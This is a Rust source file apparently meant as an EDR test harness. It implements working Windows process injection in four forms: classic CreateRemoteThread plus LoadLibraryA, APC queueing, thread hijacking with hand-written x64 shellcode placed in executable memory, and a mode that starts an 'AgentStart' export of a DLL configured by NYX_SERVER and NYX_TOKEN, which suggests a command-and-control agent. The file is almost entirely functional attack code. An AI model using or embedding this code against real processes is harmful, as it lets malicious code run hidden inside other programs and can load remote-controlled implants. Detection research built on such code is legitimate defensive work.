//! Windows process-injection test techniques.
//!
//! Deliberately plain, textbook implementations: the point is to exercise the
//! Win32 access pattern (OpenProcess / VirtualAllocEx / WriteProcessMemory /
//! CreateRemoteThread / QueueUserAPC / SetThreadContext) so a defender or an
//! EDR harness can observe it. Nothing here hides from telemetry.

#[cfg(windows)]
pub use imp::*;

#[cfg(not(windows))]
pub use other::*;

#[cfg(not(windows))]
mod other {
    pub fn run(_pid: u32, _technique: &str, _dll: &str) -> Result<String, String> {
        Err("process injection is only implemented on Windows".to_string())
    }
}

#[cfg(windows)]
mod imp {
    use std::ffi::CString;

    use windows_sys::Win32::Foundation::{CloseHandle, HANDLE, WAIT_OBJECT_0};
    use windows_sys::Win32::System::Diagnostics::Debug::WriteProcessMemory;
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Thread32First, Thread32Next, THREADENTRY32,
        TH32CS_SNAPTHREAD, TH32CS_SNAPMODULE, TH32CS_SNAPMODULE32, MODULEENTRY32, Module32First,
        Module32Next,
    };
    use windows_sys::Win32::System::LibraryLoader::{
        GetModuleHandleA, GetProcAddress, LoadLibraryA,
    };
    use windows_sys::Win32::System::Memory::{
        VirtualAllocEx, VirtualFreeEx, MEM_COMMIT, MEM_RELEASE, MEM_RESERVE, PAGE_EXECUTE_READWRITE,
        PAGE_READWRITE,
    };
    use windows_sys::Win32::System::Threading::{
        CreateRemoteThread, GetCurrentThreadId, OpenProcess, OpenThread, QueueUserAPC,
        ResumeThread, SuspendThread, WaitForSingleObject, PROCESS_CREATE_THREAD,
        PROCESS_QUERY_INFORMATION, PROCESS_VM_OPERATION, PROCESS_VM_WRITE, THREAD_GET_CONTEXT,
        THREAD_QUERY_INFORMATION, THREAD_SUSPEND_RESUME,
    };

    const THREAD_SET_CONTEXT: u32 = 0x0010;
    const CONTEXT_FULL: u32 = 0x0010_0007;

    #[repr(C, align(16))]
    struct Context {
        // Enough room for a full x64 CONTEXT (1232 bytes) with a 16-byte
        // alignment as required by the ABI.
        raw: [u8; 1232],
    }

    impl Context {
        fn new() -> Self {
            Self { raw: [0; 1232] }
        }

        fn rsp(&self) -> u64 {
            u64::from_le_bytes(self.raw[0x98..0xA0].try_into().unwrap())
        }

        fn rip(&self) -> u64 {
            u64::from_le_bytes(self.raw[0xF8..0x100].try_into().unwrap())
        }

        fn set_rsp(&mut self, value: u64) {
            self.raw[0x98..0xA0].copy_from_slice(&value.to_le_bytes());
        }

        fn set_rip(&mut self, value: u64) {
            self.raw[0xF8..0x100].copy_from_slice(&value.to_le_bytes());
        }

        fn set_flags(&mut self) {
            // CONTEXT.ContextFlags at offset 0x30
            self.raw[0x30..0x34].copy_from_slice(&CONTEXT_FULL.to_le_bytes());
        }

        fn rax(&self) -> u64 {
            u64::from_le_bytes(self.raw[0x78..0x80].try_into().unwrap())
        }

        fn rcx(&self) -> u64 {
            u64::from_le_bytes(self.raw[0x80..0x88].try_into().unwrap())
        }

        fn eflags(&self) -> u32 {
            u32::from_le_bytes(self.raw[0x44..0x48].try_into().unwrap())
        }
    }

    #[link(name = "kernel32")]
    extern "system" {
        fn GetThreadContext(hthread: HANDLE, lpcontext: *mut Context) -> i32;
        fn SetThreadContext(hthread: HANDLE, lpcontext: *const Context) -> i32;
    }

    fn last_error(what: &str) -> String {
        format!(
            "{what} failed: win32 error {}",
            std::io::Error::last_os_error().raw_os_error().unwrap_or(0)
        )
    }

    fn open_target(pid: u32) -> Result<HANDLE, String> {
        let access = PROCESS_CREATE_THREAD
            | PROCESS_QUERY_INFORMATION
            | PROCESS_VM_OPERATION
            | PROCESS_VM_WRITE;
        let handle = unsafe { OpenProcess(access, 0, pid) };
        if handle.is_null() {
            return Err(last_error("OpenProcess"));
        }
        Ok(handle)
    }

    fn module_base(pid: u32, module: &str) -> Result<u64, String> {
        let snapshot = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, pid) };
        if snapshot.is_null() {
            let snapshot = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid) };
            if snapshot.is_null() {
                return Err(last_error("CreateToolhelp32Snapshot"));
            }
            return module_base_from(snapshot, module);
        }
        module_base_from(snapshot, module)
    }

    fn module_base_from(snapshot: HANDLE, module: &str) -> Result<u64, String> {
        let want = module.to_ascii_lowercase();
        let mut entry: MODULEENTRY32 = unsafe { std::mem::zeroed() };
        entry.dwSize = std::mem::size_of::<MODULEENTRY32>() as u32;
        let mut found = None;
        let mut ok = unsafe { Module32First(snapshot, &mut entry) };
        while ok != 0 {
            let raw: Vec<u8> = entry
                .szModule
                .iter()
                .take_while(|c| **c != 0)
                .map(|c| *c as u8)
                .collect();
            let name = String::from_utf8_lossy(&raw).to_ascii_lowercase();
            if name == want {
                found = Some(entry.modBaseAddr as u64);
                break;
            }
            ok = unsafe { Module32Next(snapshot, &mut entry) };
        }
        unsafe { CloseHandle(snapshot) };
        found.ok_or_else(|| format!("module {module} not loaded in target"))
    }

    fn remote_load_library(pid: u32, dll: &str) -> Result<u64, String> {
        let process = open_target(pid)?;
        let kernel32 = unsafe { GetModuleHandleA(b"kernel32.dll\0".as_ptr()) };
        if kernel32.is_null() {
            unsafe { CloseHandle(process) };
            return Err("GetModuleHandleA(kernel32) failed".to_string());
        }
        let load_library: unsafe extern "system" fn(*mut std::ffi::c_void) -> u32 =
            unsafe { std::mem::transmute(GetProcAddress(kernel32, b"LoadLibraryA\0".as_ptr())) };
        let path = CString::new(dll).map_err(|e| e.to_string())?;
        let size = path.as_bytes_with_nul().len();
        let remote = unsafe {
            VirtualAllocEx(process, std::ptr::null(), size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)
        };
        if remote.is_null() {
            unsafe { CloseHandle(process) };
            return Err(last_error("VirtualAllocEx"));
        }
        let mut written = 0usize;
        let ok = unsafe {
            WriteProcessMemory(
                process,
                remote as *const _,
                path.as_ptr() as *const _,
                size,
                &mut written,
            )
        };
        if ok == 0 {
            unsafe {
                VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                CloseHandle(process);
            }
            return Err(last_error("WriteProcessMemory"));
        }
        let thread = unsafe {
            CreateRemoteThread(
                process,
                std::ptr::null(),
                0,
                Some(std::mem::transmute::<_, unsafe extern "system" fn(*mut std::ffi::c_void) -> u32>(load_library)),
                remote as *const _,
                0,
                std::ptr::null_mut(),
            )
        };
        if thread.is_null() {
            unsafe {
                VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                CloseHandle(process);
            }
            return Err(last_error("CreateRemoteThread"));
        }
        let wait = unsafe { WaitForSingleObject(thread, 10_000) };
        if wait != WAIT_OBJECT_0 {
            unsafe {
                CloseHandle(thread);
                VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                CloseHandle(process);
            }
            return Err("CreateRemoteThread did not finish".to_string());
        }
        unsafe {
            CloseHandle(thread);
            VirtualFreeEx(process, remote, 0, MEM_RELEASE);
            CloseHandle(process);
        }
        Ok(load_library as usize as u64)
    }

    pub fn run(pid: u32, technique: &str, dll: &str) -> Result<String, String> {
        match technique {
            "classic" | "" => {
                let addr = remote_load_library(pid, dll)?;
                Ok(format!(
                    "classic injection done: pid={pid} dll={dll} loadlibrary=0x{addr:x}"
                ))
            }
            "apc" => apc_inject(pid, dll),
            "hijack" => hijack_inject(pid, dll),
            "self" => self_inject(pid, dll),
            other => Err(format!(
                "unknown technique {other} (expected classic | apc | hijack | self)"
            )),
        }
    }

    /// Load `dll` into `pid`, resolve its `AgentStart` export and run it on a
    /// remote thread. The DLL reads its agent configuration from the target's
    /// environment (`NYX_SERVER`, `NYX_TOKEN`, `NYX_TRANSPORT`, ...).
    ///
    /// The export RVA is computed from a local copy of the same file and added
    /// to the base toolhelp reports for the target, so no remote GetProcAddress
    /// round trip is needed and the 64-bit base is never truncated to a DWORD.
    fn self_inject(pid: u32, dll: &str) -> Result<String, String> {
        let dll_c = CString::new(dll).map_err(|e| e.to_string())?;
        let local = unsafe { LoadLibraryA(dll_c.as_ptr() as *const u8) };
        if local.is_null() {
            return Err(last_error("LoadLibraryA(local)"));
        }
        let local_entry = unsafe { GetProcAddress(local, b"AgentStart\0".as_ptr()) };
        let rva = match local_entry {
            Some(function) => (function as usize) - (local as usize),
            None => {
                unsafe { windows_sys::Win32::Foundation::FreeLibrary(local) };
                return Err(format!("{dll} does not export AgentStart"));
            }
        };
        unsafe { windows_sys::Win32::Foundation::FreeLibrary(local) };

        remote_load_library(pid, dll)?;
        let module_name = std::path::Path::new(dll)
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or(dll);
        let remote_base = module_base(pid, module_name)?;
        let entry = remote_base + rva as u64;

        let process = open_target(pid)?;
        let thread = unsafe {
            CreateRemoteThread(
                process,
                std::ptr::null(),
                0,
                Some(std::mem::transmute::<usize, unsafe extern "system" fn(*mut std::ffi::c_void) -> u32>(entry as usize)),
                std::ptr::null(),
                0,
                std::ptr::null_mut(),
            )
        };
        if thread.is_null() {
            unsafe { CloseHandle(process) };
            return Err(last_error("CreateRemoteThread(AgentStart)"));
        }
        let wait = unsafe { WaitForSingleObject(thread, 2_000) };
        unsafe {
            CloseHandle(thread);
            CloseHandle(process);
        }
        Ok(format!(
            "self injection done: pid={pid} dll={dll} base=0x{remote_base:x} entry=0x{entry:x} waited={wait}"
        ))
    }

    fn apc_inject(pid: u32, dll: &str) -> Result<String, String> {
        let process = open_target(pid)?;
        let kernel32 = unsafe { GetModuleHandleA(b"kernel32.dll\0".as_ptr()) };
        let load_library = unsafe { GetProcAddress(kernel32, b"LoadLibraryA\0".as_ptr()) };
        let path = CString::new(dll).map_err(|e| e.to_string())?;
        let size = path.as_bytes_with_nul().len();
        let remote = unsafe {
            VirtualAllocEx(process, std::ptr::null(), size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)
        };
        if remote.is_null() {
            unsafe { CloseHandle(process) };
            return Err(last_error("VirtualAllocEx"));
        }
        let mut written = 0usize;
        let ok = unsafe {
            WriteProcessMemory(process, remote as *const _, path.as_ptr() as *const _, size, &mut written)
        };
        if ok == 0 {
            unsafe {
                VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                CloseHandle(process);
            }
            return Err(last_error("WriteProcessMemory"));
        }
        let target_thread = first_thread(pid, unsafe { GetCurrentThreadId() })?;
        let thread = unsafe {
            OpenThread(
                THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME | THREAD_QUERY_INFORMATION,
                0,
                target_thread,
            )
        };
        if thread.is_null() {
            unsafe {
                VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                CloseHandle(process);
            }
            return Err(last_error("OpenThread"));
        }
        let queued = unsafe {
            QueueUserAPC(
                std::mem::transmute(load_library),
                thread,
                remote as usize,
            )
        };
        unsafe {
            CloseHandle(thread);
            VirtualFreeEx(process, remote, 0, MEM_RELEASE);
            CloseHandle(process);
        }
        if queued == 0 {
            return Err(last_error("QueueUserAPC"));
        }
        Ok(format!(
            "apc injection queued: pid={pid} thread={target_thread} dll={dll}"
        ))
    }

    fn hijack_inject(pid: u32, dll: &str) -> Result<String, String> {
        let process = open_target(pid)?;
        let kernel32 = unsafe { GetModuleHandleA(b"kernel32.dll\0".as_ptr()) };
        let load_library = unsafe { GetProcAddress(kernel32, b"LoadLibraryA\0".as_ptr()) };
        let load_library = load_library
            .map(|f| f as usize as u64)
            .ok_or_else(|| "GetProcAddress(LoadLibraryA) failed".to_string())?;
        let path = CString::new(dll).map_err(|e| e.to_string())?;
        let size = path.as_bytes_with_nul().len();
        let remote = unsafe {
            VirtualAllocEx(process, std::ptr::null(), size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)
        };
        if remote.is_null() {
            unsafe { CloseHandle(process) };
            return Err(last_error("VirtualAllocEx"));
        }
        let mut written = 0usize;
        let ok = unsafe {
            WriteProcessMemory(process, remote as *const _, path.as_ptr() as *const _, size, &mut written)
        };
        if ok == 0 {
            unsafe {
                VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                CloseHandle(process);
            }
            return Err(last_error("WriteProcessMemory"));
        }

        let target_thread = match first_thread(pid, unsafe { GetCurrentThreadId() }) {
            Ok(thread) => thread,
            Err(error) => {
                unsafe {
                    VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                    CloseHandle(process);
                }
                return Err(error);
            }
        };
        let thread = unsafe {
            OpenThread(
                THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME | THREAD_QUERY_INFORMATION,
                0,
                target_thread,
            )
        };
        if thread.is_null() {
            unsafe {
                VirtualFreeEx(process, remote, 0, MEM_RELEASE);
                CloseHandle(process);
            }
            return Err(last_error("OpenThread"));
        }

        let cleanup = |process: HANDLE, thread: HANDLE, remote: *mut core::ffi::c_void, tramp: *mut core::ffi::c_void| unsafe {
            CloseHandle(thread);
            if !tramp.is_null() {
                VirtualFreeEx(process, tramp, 0, MEM_RELEASE);
            }
            VirtualFreeEx(process, remote, 0, MEM_RELEASE);
            CloseHandle(process);
        };

        unsafe { SuspendThread(thread) };
        let mut context = Context::new();
        context.set_flags();
        if unsafe { GetThreadContext(thread, &mut context) } == 0 {
            let error = last_error("GetThreadContext");
            unsafe { ResumeThread(thread) };
            cleanup(process, thread, remote, std::ptr::null_mut());
            return Err(error);
        }
        let old_rip = context.rip();
        let old_rsp = context.rsp();
        let old_rax = context.rax();
        let old_rcx = context.rcx();
        let old_eflags = context.eflags();

        // x64 trampoline: save volatile registers, call LoadLibraryA(path),
        // restore every register we touched (including flags) and resume the
        // original thread at old_rip with the original stack.
        let mut code: Vec<u8> = Vec::with_capacity(180);
        // push rdx; push r8; push r9; push r10; push r11; push rbp
        code.extend_from_slice(&[0x52, 0x41, 0x50, 0x41, 0x51, 0x41, 0x52, 0x41, 0x53, 0x55]);
        // mov rbp, rsp ; and rsp, -16 ; sub rsp, 0x20
        code.extend_from_slice(&[0x48, 0x89, 0xE5, 0x48, 0x83, 0xE4, 0xF0, 0x48, 0x83, 0xEC, 0x20]);
        // mov rcx, remote ; mov rax, load_library ; call rax
        code.extend_from_slice(&[0x48, 0xB9]);
        code.extend_from_slice(&(remote as u64).to_le_bytes());
        code.extend_from_slice(&[0x48, 0xB8]);
        code.extend_from_slice(&load_library.to_le_bytes());
        code.extend_from_slice(&[0xFF, 0xD0]);
        // mov rsp, rbp ; pop rbp ; pop r11 ; pop r10 ; pop r9 ; pop r8 ; pop rdx
        code.extend_from_slice(&[0x48, 0x89, 0xEC, 0x5D, 0x41, 0x5B, 0x41, 0x5A, 0x41, 0x59, 0x41, 0x58, 0x5A]);
        // mov rax, old_rax ; mov rcx, old_rcx
        code.extend_from_slice(&[0x48, 0xB8]);
        code.extend_from_slice(&old_rax.to_le_bytes());
        code.extend_from_slice(&[0x48, 0xB9]);
        code.extend_from_slice(&old_rcx.to_le_bytes());
        // push imm32 old_eflags ; popfq
        code.extend_from_slice(&[0x68]);
        code.extend_from_slice(&(old_eflags & 0x0000_0CD5).to_le_bytes());
        code.push(0x9D);
        // mov rsp, old_rsp ; jmp qword ptr [rip+0] ; dq old_rip
        code.extend_from_slice(&[0x48, 0xBC]);
        code.extend_from_slice(&old_rsp.to_le_bytes());
        code.extend_from_slice(&[0xFF, 0x25, 0x00, 0x00, 0x00, 0x00]);
        code.extend_from_slice(&old_rip.to_le_bytes());

        let tramp = unsafe {
            VirtualAllocEx(process, std::ptr::null(), 256, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        };
        if tramp.is_null() {
            let error = last_error("VirtualAllocEx(trampoline)");
            unsafe { ResumeThread(thread) };
            cleanup(process, thread, remote, std::ptr::null_mut());
            return Err(error);
        }
        let mut cw = 0usize;
        if unsafe {
            WriteProcessMemory(process, tramp as *const _, code.as_ptr() as *const _, code.len(), &mut cw)
        } == 0
        {
            let error = last_error("WriteProcessMemory(trampoline)");
            unsafe { ResumeThread(thread) };
            cleanup(process, thread, remote, tramp);
            return Err(error);
        }

        context.set_rip(tramp as u64);
        let set = unsafe { SetThreadContext(thread, &context) };
        let resumed = unsafe { ResumeThread(thread) };
        if set == 0 {
            let error = last_error("SetThreadContext");
            unsafe { cleanup(process, thread, remote, tramp) };
            return Err(error);
        }
        // Wait for the hijacked thread to come back to user mode and run the
        // trampoline (a thread parked in a long Sleep only gets there when it
        // wakes up). Poll the target's module list for the DLL.
        let leaf = dll
            .rsplit(['\\', '/'])
            .next()
            .unwrap_or(dll)
            .to_ascii_lowercase();
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        let mut loaded = false;
        while std::time::Instant::now() < deadline {
            std::thread::sleep(std::time::Duration::from_millis(150));
            if module_loaded(pid, &leaf) {
                loaded = true;
                break;
            }
        }
        unsafe {
            cleanup(process, thread, remote, tramp);
        }
        Ok(format!(
            "thread hijack done: pid={pid} thread={target_thread} old_rip=0x{old_rip:x} resumed={resumed} module_loaded={loaded}"
        ))
    }

    fn module_loaded(pid: u32, module: &str) -> bool {
        module_base(pid, module).is_ok()
    }

    fn first_thread(pid: u32, self_tid: u32) -> Result<u32, String> {
        let snapshot = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0) };
        if snapshot.is_null() {
            return Err(last_error("CreateToolhelp32Snapshot(threads)"));
        }
        let mut entry: THREADENTRY32 = unsafe { std::mem::zeroed() };
        entry.dwSize = std::mem::size_of::<THREADENTRY32>() as u32;
        let mut ok = unsafe { Thread32First(snapshot, &mut entry) };
        let mut found = None;
        while ok != 0 {
            if entry.th32OwnerProcessID == pid && entry.th32ThreadID != self_tid {
                found = Some(entry.th32ThreadID);
                break;
            }
            ok = unsafe { Thread32Next(snapshot, &mut entry) };
        }
        unsafe { CloseHandle(snapshot) };
        found.ok_or_else(|| format!("no thread found for pid {pid}"))
    }

}
